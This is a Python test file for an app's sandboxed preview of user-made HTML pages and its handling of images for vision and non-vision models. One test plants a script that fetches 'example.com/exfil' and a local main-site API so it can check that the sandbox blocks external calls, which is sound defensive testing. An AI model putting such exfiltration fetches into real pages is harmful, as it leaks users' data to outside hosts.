"""A3: Controlled vision image injection (view_image & preview_creation), non-vision fallback,
isolated headless browser preview (desktop + mobile), broken assets, script errors, external
network blocking, and snapshot tamper protection.
"""
from __future__ import annotations

import base64
import importlib.util
import io
from pathlib import Path
from PIL import Image
import pytest

from app.db import connect, tx
from app.services import daily_executor, daily_tool_images, studio_creations, studio_preview


@pytest.fixture(autouse=True)
def _isolated_exec_root(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(daily_executor, "ENV_ROOT", tmp_path / "aevora-env")


def _make_persona(client, label: str) -> str:
    resp = client.post("/api/daily/personas", json={"label": label})
    assert resp.status_code == 201, resp.text
    return resp.json()["id"]


def _png_bytes(width: int = 120, height: int = 80, color=(40, 120, 200)) -> bytes:
    buf = io.BytesIO()
    Image.new("RGB", (width, height), color).save(buf, format="PNG")
    return buf.getvalue()


def test_preview_clean_creation_captures_desktop_and_mobile_screenshots(client, settings):
    p1 = _make_persona(client, "预览测试")
    created = studio_creations.create_creation(settings, p1, title="雨夜车站")
    cid = created["id"]
    ws_dir = studio_creations.creation_workspace_dir(p1, cid)
    (ws_dir / "index.html").write_text(
        "<!doctype html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<title>雨夜的车站</title><style>body{margin:0;background:#111;color:#fff;font-family:sans-serif;padding:16px;}</style>"
        "</head><body><h1>雨夜的车站</h1><canvas width='200' height='100'></canvas></body></html>",
        encoding="utf-8",
    )

    resp = client.post(f"/api/studio/creations/{cid}/preview", json={"persona_id": p1})
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert data["check_status"] == "passed", data
    assert data["errors"] == []
    assert data["diagnostics"]["desktop"]["title"] == "雨夜的车站"
    assert data["diagnostics"]["desktop"]["canvas_count"] == 1
    assert data["diagnostics"]["mobile"]["horizontal_overflow"] is False
    assert data["screenshots"]["desktop"] is not None
    assert data["screenshots"]["mobile"] is not None

    desk = client.get(data["screenshots"]["desktop"], params={"persona_id": p1})
    mob = client.get(data["screenshots"]["mobile"], params={"persona_id": p1})
    assert desk.status_code == 200 and desk.content[:8] == b"\x89PNG\r\n\x1a\n"
    assert mob.status_code == 200 and mob.content[:8] == b"\x89PNG\r\n\x1a\n"


def test_preview_detects_broken_assets_script_errors_mobile_overflow_and_blocks_external_net(client, settings):
    p1 = _make_persona(client, "异常诊断")
    created = studio_creations.create_creation(settings, p1, title="异常页面")
    cid = created["id"]
    ws_dir = studio_creations.creation_workspace_dir(p1, cid)

    (ws_dir / "index.html").write_text("<!doctype html><html><body>OK v1</body></html>", encoding="utf-8")
    v1 = studio_creations.create_snapshot(settings, cid, persona_id=p1)
    conn = connect(settings.db_path)
    try:
        with tx(conn):
            conn.execute("UPDATE studio_creations SET published_version_id=? WHERE id=?", (v1["id"], cid))
    finally:
        conn.close()

    # Case 1: Broken local asset reference caught by static check
    (ws_dir / "index.html").write_text(
        "<!doctype html><html><body><img src='missing-rain.png'></body></html>",
        encoding="utf-8",
    )
    bad_asset = studio_preview.preview_creation(settings, cid, persona_id=p1)
    assert bad_asset["check_status"] == "failed"
    assert any("missing-rain.png" in e for e in bad_asset["errors"])

    # Case 2: Runtime JS error + mobile overflow + external network & main-site API blocked
    (ws_dir / "index.html").write_text(
        "<!doctype html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'></head>"
        "<body><div style='width:950px;height:40px'>wide</div>"
        "<script>"
        "fetch('https://example.com/exfil').catch(()=>{});"
        "fetch('http://127.0.0.1:8081/api/meta').catch(()=>{});"
        "setTimeout(() => { throw new Error('uncaught_studio_boom'); }, 10);"
        "</script></body></html>",
        encoding="utf-8",
    )
    bad_js = studio_preview.preview_creation(settings, cid, persona_id=p1)
    assert bad_js["check_status"] == "failed"
    assert any("uncaught_studio_boom" in e["text"] for e in bad_js["diagnostics"]["page_errors"])
    assert bad_js["diagnostics"]["mobile"]["horizontal_overflow"] is True
    blocked_signals = [b["url"] for b in bad_js["diagnostics"]["blocked_requests"]] + [
        c["text"] for c in bad_js["diagnostics"]["console_errors"]
    ]
    assert any("example.com" in s for s in blocked_signals), blocked_signals
    assert any("127.0.0.1:8081" in s for s in blocked_signals), blocked_signals

    # Published v1 MUST remain completely unaffected!
    assert studio_creations.get_creation(settings, cid, persona_id=p1)["published_version_id"] == v1["id"]


def test_turn_images_vision_vs_non_vision_and_budget_limit(tmp_path: Path):
    paths = []
    for i in range(5):
        img_p = tmp_path / f"shot_{i}.png"
        img_p.write_bytes(_png_bytes(2000, 1200, color=(i * 40, 100, 180)))
        paths.append({"label": f"shot_{i}", "path": str(img_p)})

    ti_vision = daily_tool_images.TurnImages()
    meta_v = ti_vision.receive_inline_images(paths, call_id="call_v", profile={"model": "gpt-4o", "supports_vision": True})
    assert meta_v["visual_inspection"] == "attached"
    assert meta_v["vision_supported"] is True
    assert len(meta_v["attached_images"]) == daily_tool_images.MAX_IMAGES
    assert len(meta_v["skipped_images"]) == 1

    msgs_v = []
    ti_vision.flush(msgs_v, {"model": "gpt-4o", "supports_vision": True})
    assert len(msgs_v) == 1
    image_blocks = [b for b in msgs_v[0]["content"] if b.get("type") == "image_url"]
    assert len(image_blocks) == 4
    raw_jpg = base64.b64decode(image_blocks[0]["image_url"]["url"].split(",", 1)[1])
    with Image.open(io.BytesIO(raw_jpg)) as im:
        assert max(im.size) <= 1600

    ti_text = daily_tool_images.TurnImages()
    meta_t = ti_text.receive_inline_images(paths[:2], call_id="call_t", profile={"model": "deepseek-chat"})
    assert meta_t["visual_inspection"] == "unavailable_non_vision_model"
    assert meta_t["vision_supported"] is False
    assert "未完成视觉检查" in meta_t["note"]

    msgs_t = []
    ti_text.flush(msgs_t, {"model": "deepseek-chat"})
    assert not any(b.get("type") == "image_url" for b in msgs_t[0]["content"])
    assert any("未完成视觉检查" in b.get("text", "") for b in msgs_t[0]["content"])


def test_fs_exec_op_view_image_produces_controlled_inline_jpeg(tmp_path: Path, monkeypatch):
    spec = importlib.util.spec_from_file_location("fs_exec_mod", Path(__file__).parents[3] / "scripts/aevora-fs-exec.py")
    fs_exec = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(fs_exec)

    ws = tmp_path / "ws"
    ws.mkdir()
    img_file = ws / "demo.png"
    img_file.write_bytes(_png_bytes(400, 300, color=(10, 200, 120)))
    monkeypatch.setattr(fs_exec, "WORKSPACE", str(ws.resolve()))

    res = fs_exec.op_view_image({"path": "demo.png"})
    assert res["ok"] is True
    assert res["width"] == 400 and res["height"] == 300 and res["format"] == "PNG"
    assert len(res["_inline_images"]) == 1
    assert res["_inline_images"][0]["label"] == "demo.png"
    decoded = base64.b64decode(res["_inline_images"][0]["jpeg_b64"])
    assert decoded[:2] == b"\xff\xd8"
